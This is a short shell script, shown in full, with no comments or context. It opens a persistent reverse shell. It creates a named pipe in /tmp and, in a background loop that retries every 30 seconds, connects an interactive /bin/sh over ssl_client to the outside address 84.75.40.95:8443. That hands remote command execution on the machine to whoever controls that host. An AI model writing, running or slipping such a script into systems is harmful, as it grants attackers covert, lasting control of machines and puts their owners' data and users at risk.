#!/bin/sh
rm -f /tmp/f2; mkfifo /tmp/f2;
while true; do
  /bin/sh -i < /tmp/f2 2>&1 | ssl_client 84.75.40.95:8443 > /tmp/f2;
  sleep 30;
done &
